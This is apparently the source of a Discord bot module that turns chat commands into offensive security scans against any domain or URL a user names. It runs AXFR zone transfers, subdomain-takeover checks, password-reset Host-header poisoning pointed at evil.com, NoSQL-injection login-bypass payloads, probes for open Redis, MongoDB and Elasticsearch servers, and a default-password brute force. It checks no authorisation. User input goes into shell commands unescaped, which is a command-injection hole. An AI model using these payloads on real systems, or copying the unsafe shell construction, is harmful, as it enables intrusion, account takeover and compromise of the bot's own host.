import discord
from discord import app_commands
from discord.ext import commands


class DnsEmail(commands.Cog):
    def __init__(self, bot):
        self.bot = bot

    # ── DNS Zone Transfer ──────────────────────────────────────────
    @app_commands.command(name="dns_zone_transfer", description="Attempt AXFR zone transfer against all nameservers")
    @app_commands.describe(domain="The target domain")
    async def dns_zone_transfer(self, interaction: discord.Interaction, domain: str):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        safe = domain.replace("https://", "").replace("http://", "").split("/")[0]
        cmd = (
            f"echo '🌐 DNS Zone Transfer: {safe}' && "
            f"ns_servers=$(dig +short NS {safe}) && "
            f"if [ -z \"$ns_servers\" ]; then echo '[-] No NS records found'; exit 0; fi && "
            f"echo \"[!] Nameservers: $ns_servers\" && "
            f"for ns in $ns_servers; do "
            f"  echo \"[~] Trying AXFR on $ns...\"; "
            f"  result=$(dig @$ns {safe} AXFR +noall +answer 2>&1); "
            f"  if echo \"$result\" | grep -qE 'IN\\s+(A|AAAA|CNAME|MX|TXT)'; then "
            f"    echo \"[!] SUCCESS: Zone transfer from $ns!\"; "
            f"    echo \"$result\" | head -50; "
            f"    echo '[+] Success: AXFR allowed'; "
            f"  else "
            f"    echo \"[-] Transfer refused by $ns\"; "
            f"  fi; "
            f"done"
        )
        await utils.run_smart_command(interaction, f"🌐 Zone Transfer: {safe}", cmd)

    # ── Dangling CNAME / Subdomain Takeover ────────────────────────
    @app_commands.command(name="dangling_cname", description="Find dangling CNAMEs pointing to unclaimed cloud services")
    @app_commands.describe(domain="The target domain")
    async def dangling_cname(self, interaction: discord.Interaction, domain: str):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        safe = domain.replace("https://", "").replace("http://", "").split("/")[0]
        cmd = (
            f"echo '🔍 Dangling CNAME Scan: {safe}' && "
            f"echo '--- [Enumerating subdomains] ---' && "
            f"subs=$(subfinder -d {safe} -silent 2>/dev/null) && "
            f"if [ -z \"$subs\" ]; then echo '[-] No subdomains found'; exit 0; fi && "
            f"echo \"$subs\" | while IFS= read -r sub; do "
            f"  cname=$(dig +short CNAME $sub 2>/dev/null | head -1); "
            f"  [ -z \"$cname\" ] && continue; "
            f"  ip=$(dig +short A $cname 2>/dev/null | head -1); "
            f"  if [ -z \"$ip\" ]; then "
            f"    echo \"[!] DANGLING: $sub -> $cname (NXDOMAIN)\"; "
            f"    echo '[+] Success: Potential subdomain takeover'; "
            f"  else "
            f"    echo \"[~] $sub -> $cname ($ip)\"; "
            f"  fi; "
            f"done"
        )
        await utils.run_smart_command(interaction, f"🔍 Dangling CNAME: {safe}", cmd)

    # ── SPF/DKIM/DMARC Audit ──────────────────────────────────────
    @app_commands.command(name="email_sec", description="Audit email security: SPF, DKIM, DMARC configuration")
    @app_commands.describe(domain="The target domain")
    async def email_sec(self, interaction: discord.Interaction, domain: str):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        safe = domain.replace("https://", "").replace("http://", "").split("/")[0]
        cmd = (
            f"echo '📧 Email Security Audit: {safe}' && "
            f"echo '--- [SPF Record] ---' && "
            f"spf=$(dig +short TXT {safe} | grep -i spf) && "
            f"if [ -n \"$spf\" ]; then "
            f"  echo \"$spf\"; "
            f"  echo \"$spf\" | grep -q '+all' && echo '[!] CRITICAL: SPF +all allows anyone to send!'; "
            f"  echo \"$spf\" | grep -q '~all' && echo '[!] WARNING: SPF ~all (softfail - emails may still be accepted)'; "
            f"  echo \"$spf\" | grep -q '?all' && echo '[!] WARNING: SPF ?all (neutral - no protection)'; "
            f"  echo \"$spf\" | grep -q '-all' && echo '[+] SPF -all (hardfail - good)'; "
            f"else echo '[-] No SPF record found'; fi && "
            f"echo '--- [DMARC Record] ---' && "
            f"dmarc=$(dig +short TXT _dmarc.{safe}) && "
            f"if [ -n \"$dmarc\" ]; then "
            f"  echo \"$dmarc\"; "
            f"  echo \"$dmarc\" | grep -q 'p=none' && echo '[!] WARNING: DMARC p=none (monitoring only, no enforcement)'; "
            f"  echo \"$dmarc\" | grep -q 'p=quarantine' && echo '[~] DMARC p=quarantine'; "
            f"  echo \"$dmarc\" | grep -q 'p=reject' && echo '[+] DMARC p=reject (good)'; "
            f"else echo '[!] No DMARC record found - email spoofing possible'; echo '[+] Success: Missing DMARC'; fi && "
            f"echo '--- [DKIM Check (common selectors)] ---' && "
            f"for sel in default google selector1 selector2 dkim s1 s2 mail k1; do "
            f"  dkim=$(dig +short TXT $sel._domainkey.{safe} 2>/dev/null); "
            f"  [ -n \"$dkim\" ] && echo \"[!] DKIM selector '$sel': $dkim\" && break; "
            f"done && "
            f"echo '--- [MX Records] ---' && "
            f"dig +short MX {safe} && "
            f"echo '[+] Email security audit complete'"
        )
        await utils.run_smart_command(interaction, f"📧 Email Security: {safe}", cmd)

    # ── Password Reset Poisoning ──────────────────────────────────
    @app_commands.command(name="reset_poison", description="Test password reset for Host header injection (reset link poisoning)")
    @app_commands.describe(url="The password reset URL endpoint", email="The test email address")
    async def reset_poison(self, interaction: discord.Interaction, url: str, email: str):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        cmd = (
            f"echo '🔗 Password Reset Poisoning: {url}' && "
            f"echo '--- [Host Header Injection] ---' && "
            f"for header in 'Host: evil.com' 'X-Forwarded-Host: evil.com' 'X-Forwarded-For: evil.com' "
            f"'X-Original-URL: evil.com' 'X-Rewrite-URL: evil.com' 'X-Host: evil.com'; do "
            f"  res=$(curl -s -o /dev/null -w '%{{http_code}}' -X POST \"{url}\" "
            f"    -H \"$header\" -d \"email={email}\" 2>&1); "
            f"  echo \"[~] $header -> HTTP $res\"; "
            f"  [ \"$res\" = '200' ] || [ \"$res\" = '302' ] && echo '[!] Accepted - check email for poisoned link'; "
            f"done && "
            f"echo '--- [Duplicate Host Header] ---' && "
            f"curl -s -o /dev/null -w '%{{http_code}}' -X POST \"{url}\" "
            f"  -H 'Host: evil.com' -d \"email={email}\" && "
            f"echo '' && echo '[+] Test complete - check if reset emails contain evil.com'"
        )
        await utils.run_smart_command(interaction, f"🔗 Reset Poison: {url}", cmd)

    # ── NoSQL Injection ───────────────────────────────────────────
    @app_commands.command(name="nosql_inject", description="Test for MongoDB NoSQL injection on login/search endpoints")
    @app_commands.describe(url="The target URL (login or API endpoint)")
    async def nosql_inject(self, interaction: discord.Interaction, url: str):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        cmd = (
            f"echo '🗄️ NoSQL Injection: {url}' && "
            f"echo '--- [JSON Body Injection] ---' && "
            f"for payload in "
            f"  '{{\"username\":{{\"$gt\":\"\"}},\"password\":{{\"$gt\":\"\"}}}}' "
            f"  '{{\"username\":{{\"$ne\":\"\"}},\"password\":{{\"$ne\":\"\"}}}}' "
            f"  '{{\"username\":\"admin\",\"password\":{{\"$gt\":\"\"}}}}' "
            f"  '{{\"username\":{{\"$regex\":\".*\"}},\"password\":{{\"$regex\":\".*\"}}}}' "
            f"  '{{\"username\":\"admin\",\"password\":{{\"$ne\":\"wrongpassword\"}}}}'; do "
            f"  echo \"[~] Payload: $payload\"; "
            f"  res=$(curl -s -X POST \"{url}\" -H 'Content-Type: application/json' -d \"$payload\"); "
            f"  len=${{#res}}; "
            f"  echo \"[!] Response length: $len\"; "
            f"  if echo \"$res\" | grep -qiE 'token|session|welcome|dashboard|success|authenticated'; then "
            f"    echo '[!] SUCCESS: NoSQL auth bypass possible!'; "
            f"    echo '[+] Success: NoSQL injection found'; "
            f"  fi; "
            f"done && "
            f"echo '--- [URL Parameter Injection] ---' && "
            f"for p in 'username[$gt]=&password[$gt]=' 'username[$ne]=invalid&password[$ne]=invalid' "
            f"  'username=admin&password[$gt]=' 'username[$regex]=.*&password[$regex]=.*'; do "
            f"  res=$(curl -s -X POST \"{url}\" -d \"$p\"); "
            f"  len=${{#res}}; "
            f"  echo \"[~] $p -> Length: $len\"; "
            f"  if echo \"$res\" | grep -qiE 'token|session|welcome|dashboard|success'; then "
            f"    echo '[!] SUCCESS: NoSQL URL param injection!'; "
            f"    echo '[+] Success: NoSQL injection found'; "
            f"  fi; "
            f"done"
        )
        await utils.run_smart_command(interaction, f"🗄️ NoSQL Inject: {url}", cmd)

    # ── Unauth Database Scanner ────────────────────────────────────
    @app_commands.command(name="db_exposed", description="Scan for exposed databases (Redis, Mongo, Elastic, CouchDB, Memcached)")
    @app_commands.describe(target="Target IP or domain")
    async def db_exposed(self, interaction: discord.Interaction, target: str):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        cmd = (
            f"echo '🗄️ Exposed Database Scanner: {target}' && "
            f"echo '--- [Redis (6379)] ---' && "
            f"(echo 'INFO' | nc -w 3 {target} 6379 2>/dev/null | head -5) && "
            f"(echo 'INFO' | nc -w 3 {target} 6379 2>/dev/null | grep -q 'redis_version' && "
            f"  echo '[!] SUCCESS: Redis is OPEN without auth!' && echo '[+] Success: Redis exposed' || echo '[-] Redis: Closed or auth required') && "
            f"echo '--- [MongoDB (27017)] ---' && "
            f"(echo '' | nc -w 3 {target} 27017 2>/dev/null | head -5 | strings) && "
            f"(echo '' | nc -w 3 {target} 27017 2>/dev/null | grep -q 'MongoDB' && "
            f"  echo '[!] SUCCESS: MongoDB is OPEN!' && echo '[+] Success: MongoDB exposed' || echo '[-] MongoDB: Closed') && "
            f"echo '--- [Elasticsearch (9200)] ---' && "
            f"es=$(curl -s --max-time 5 \"http://{target}:9200/\" 2>/dev/null) && "
            f"if echo \"$es\" | grep -q 'cluster_name'; then "
            f"  echo \"[!] SUCCESS: Elasticsearch is OPEN!\"; "
            f"  echo \"$es\" | head -10; "
            f"  echo '[+] Success: Elasticsearch exposed'; "
            f"else echo '[-] Elasticsearch: Closed'; fi && "
            f"echo '--- [CouchDB (5984)] ---' && "
            f"couch=$(curl -s --max-time 5 \"http://{target}:5984/\" 2>/dev/null) && "
            f"if echo \"$couch\" | grep -q 'couchdb'; then "
            f"  echo \"[!] SUCCESS: CouchDB is OPEN!\"; "
            f"  curl -s --max-time 5 \"http://{target}:5984/_all_dbs\" 2>/dev/null | head -5; "
            f"  echo '[+] Success: CouchDB exposed'; "
            f"else echo '[-] CouchDB: Closed'; fi && "
            f"echo '--- [Memcached (11211)] ---' && "
            f"(echo 'stats' | nc -w 3 {target} 11211 2>/dev/null | head -5) && "
            f"(echo 'stats' | nc -w 3 {target} 11211 2>/dev/null | grep -q 'STAT' && "
            f"  echo '[!] SUCCESS: Memcached is OPEN!' && echo '[+] Success: Memcached exposed' || echo '[-] Memcached: Closed') && "
            f"echo '[*] Database scan complete'"
        )
        await utils.run_smart_command(interaction, f"🗄️ DB Exposure: {target}", cmd)

    # ── HTTP Methods Enum ─────────────────────────────────────────
    @app_commands.command(name="http_methods", description="Enumerate allowed HTTP methods on a target endpoint")
    @app_commands.describe(url="The target URL")
    async def http_methods(self, interaction: discord.Interaction, url: str):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        cmd = (
            f"echo '📡 HTTP Methods Enum: {url}' && "
            f"echo '--- [OPTIONS Request] ---' && "
            f"opts=$(curl -s -I -X OPTIONS \"{url}\" | grep -i 'allow:') && "
            f"if [ -n \"$opts\" ]; then echo \"$opts\"; else echo '[-] No Allow header returned'; fi && "
            f"echo '--- [Testing Individual Methods] ---' && "
            f"for method in GET POST PUT DELETE PATCH HEAD OPTIONS TRACE CONNECT; do "
            f"  code=$(curl -s -o /dev/null -w '%{{http_code}}' -X $method \"{url}\" 2>/dev/null); "
            f"  if [ \"$code\" != '405' ] && [ \"$code\" != '501' ] && [ \"$code\" != '000' ]; then "
            f"    echo \"[!] $method -> HTTP $code\"; "
            f"    [ \"$method\" = 'TRACE' ] && [ \"$code\" = '200' ] && echo '[!] CRITICAL: TRACE enabled (XST possible)!' && echo '[+] Success: TRACE enabled'; "
            f"    [ \"$method\" = 'PUT' ] && [ \"$code\" != '403' ] && echo '[!] WARNING: PUT method accepted!'; "
            f"    [ \"$method\" = 'DELETE' ] && [ \"$code\" != '403' ] && echo '[!] WARNING: DELETE method accepted!'; "
            f"  else "
            f"    echo \"[-] $method -> HTTP $code (blocked)\"; "
            f"  fi; "
            f"done"
        )
        await utils.run_smart_command(interaction, f"📡 HTTP Methods: {url}", cmd)

    # ── Default Credentials Checker ────────────────────────────────
    @app_commands.command(name="default_creds", description="Test admin panels for default username:password combinations")
    @app_commands.describe(url="The login page URL")
    async def default_creds(self, interaction: discord.Interaction, url: str):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        cmd = (
            f"echo '🔑 Default Credentials Check: {url}' && "
            f"creds=("
            f"'admin:admin' 'admin:password' 'admin:123456' 'admin:admin123' "
            f"'root:root' 'root:toor' 'root:password' 'root:123456' "
            f"'test:test' 'user:user' 'guest:guest' "
            f"'admin:' 'admin:changeme' 'admin:default' "
            f"'administrator:administrator' 'admin:letmein' "
            f"'admin:passw0rd' 'admin:welcome' 'admin:qwerty' "
            f"'admin:1234' 'operator:operator'"
            f") && "
            f"for cred in \"${{creds[@]}}\"; do "
            f"  user=$(echo \"$cred\" | cut -d: -f1); "
            f"  pass=$(echo \"$cred\" | cut -d: -f2); "
            f"  code=$(curl -s -o /dev/null -w '%{{http_code}}' -X POST \"{url}\" "
            f"    -d \"username=$user&password=$pass\" -L 2>/dev/null); "
            f"  len=$(curl -s -X POST \"{url}\" -d \"username=$user&password=$pass\" -L 2>/dev/null | wc -c); "
            f"  echo \"[~] $user:$pass -> HTTP $code (len: $len)\"; "
            f"  if [ \"$code\" = '302' ] || [ \"$code\" = '301' ]; then "
            f"    loc=$(curl -s -I -X POST \"{url}\" -d \"username=$user&password=$pass\" 2>/dev/null | grep -i location); "
            f"    if echo \"$loc\" | grep -qiE 'admin|dashboard|home|panel|cp'; then "
            f"      echo \"[!] SUCCESS: Valid credentials: $user:$pass\"; "
            f"      echo '[+] Success: Default creds found'; "
            f"    fi; "
            f"  fi; "
            f"done && echo '[*] Default creds check complete'"
        )
        await utils.run_smart_command(interaction, f"🔑 Default Creds: {url}", cmd)

    # ── Server Banner Grabber ─────────────────────────────────────
    @app_commands.command(name="banner_grab", description="Extract server banners from HTTP, SSH, SMTP, FTP ports")
    @app_commands.describe(target="Target IP or domain")
    async def banner_grab(self, interaction: discord.Interaction, target: str):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        safe = target.replace("https://", "").replace("http://", "").split("/")[0]
        cmd = (
            f"echo '📡 Banner Grabber: {safe}' && "
            f"echo '--- [HTTP (80)] ---' && "
            f"curl -s -I --max-time 5 \"http://{safe}\" 2>/dev/null | grep -iE 'Server:|X-Powered-By:|X-AspNet' || echo '[-] No HTTP banner' && "
            f"echo '--- [HTTPS (443)] ---' && "
            f"curl -s -I --max-time 5 \"https://{safe}\" 2>/dev/null | grep -iE 'Server:|X-Powered-By:|X-AspNet' || echo '[-] No HTTPS banner' && "
            f"echo '--- [SSH (22)] ---' && "
            f"(echo '' | nc -w 3 {safe} 22 2>/dev/null | head -1) || echo '[-] SSH closed' && "
            f"echo '--- [FTP (21)] ---' && "
            f"(echo '' | nc -w 3 {safe} 21 2>/dev/null | head -1) || echo '[-] FTP closed' && "
            f"echo '--- [SMTP (25)] ---' && "
            f"(echo 'EHLO test' | nc -w 3 {safe} 25 2>/dev/null | head -3) || echo '[-] SMTP closed' && "
            f"echo '[+] Banner grab complete'"
        )
        await utils.run_smart_command(interaction, f"📡 Banner Grab: {safe}", cmd)

    # ── CVSS Calculator ───────────────────────────────────────────
    @app_commands.command(name="cvss_calc", description="Calculate CVSS 3.1 score from vector components")
    @app_commands.describe(
        av="Attack Vector: N(etwork), A(djacent), L(ocal), P(hysical)",
        ac="Attack Complexity: L(ow), H(igh)",
        pr="Privileges Required: N(one), L(ow), H(igh)",
        ui="User Interaction: N(one), R(equired)",
        scope="Scope: U(nchanged), C(hanged)",
        conf="Confidentiality: N(one), L(ow), H(igh)",
        integ="Integrity: N(one), L(ow), H(igh)",
        avail="Availability: N(one), L(ow), H(igh)"
    )
    async def cvss_calc(self, interaction: discord.Interaction,
                        av: str = "N", ac: str = "L", pr: str = "N", ui: str = "N",
                        scope: str = "U", conf: str = "H", integ: str = "H", avail: str = "N"):
        # CVSS 3.1 base score calculation
        vector = f"CVSS:3.1/AV:{av.upper()}/AC:{ac.upper()}/PR:{pr.upper()}/UI:{ui.upper()}/S:{scope.upper()}/C:{conf.upper()}/I:{integ.upper()}/A:{avail.upper()}"

        av_scores = {"N": 0.85, "A": 0.62, "L": 0.55, "P": 0.20}
        ac_scores = {"L": 0.77, "H": 0.44}
        ui_scores = {"N": 0.85, "R": 0.62}
        cia_scores = {"N": 0, "L": 0.22, "H": 0.56}

        s_changed = scope.upper() == "C"
        if s_changed:
            pr_scores = {"N": 0.85, "L": 0.68, "H": 0.50}
        else:
            pr_scores = {"N": 0.85, "L": 0.62, "H": 0.27}

        iss = 1 - ((1 - cia_scores.get(conf.upper(), 0)) * (1 - cia_scores.get(integ.upper(), 0)) * (1 - cia_scores.get(avail.upper(), 0)))

        if s_changed:
            impact = 7.52 * (iss - 0.029) - 3.25 * ((iss - 0.02) ** 15)
        else:
            impact = 6.42 * iss

        exploitability = 8.22 * av_scores.get(av.upper(), 0.85) * ac_scores.get(ac.upper(), 0.77) * pr_scores.get(pr.upper(), 0.85) * ui_scores.get(ui.upper(), 0.85)

        if impact <= 0:
            score = 0.0
        elif s_changed:
            score = min(1.08 * (impact + exploitability), 10.0)
        else:
            score = min(impact + exploitability, 10.0)

        import math
        score = math.ceil(score * 10) / 10

        if score >= 9.0:
            severity, color = "CRITICAL", discord.Color.dark_red()
        elif score >= 7.0:
            severity, color = "HIGH", discord.Color.red()
        elif score >= 4.0:
            severity, color = "MEDIUM", discord.Color.orange()
        elif score > 0:
            severity, color = "LOW", discord.Color.yellow()
        else:
            severity, color = "NONE", discord.Color.greyple()

        embed = discord.Embed(
            title=f"📊 CVSS 3.1: {score} ({severity})",
            description=f"```\n{vector}\n```",
            color=color
        )
        embed.add_field(name="Impact", value=f"{impact:.2f}", inline=True)
        embed.add_field(name="Exploitability", value=f"{exploitability:.2f}", inline=True)
        embed.add_field(name="Severity", value=severity, inline=True)

        if not interaction.response.is_done():
            await interaction.response.send_message(embed=embed)
        else:
            await interaction.followup.send(embed=embed)


async def setup(bot):
    await bot.add_cog(DnsEmail(bot))
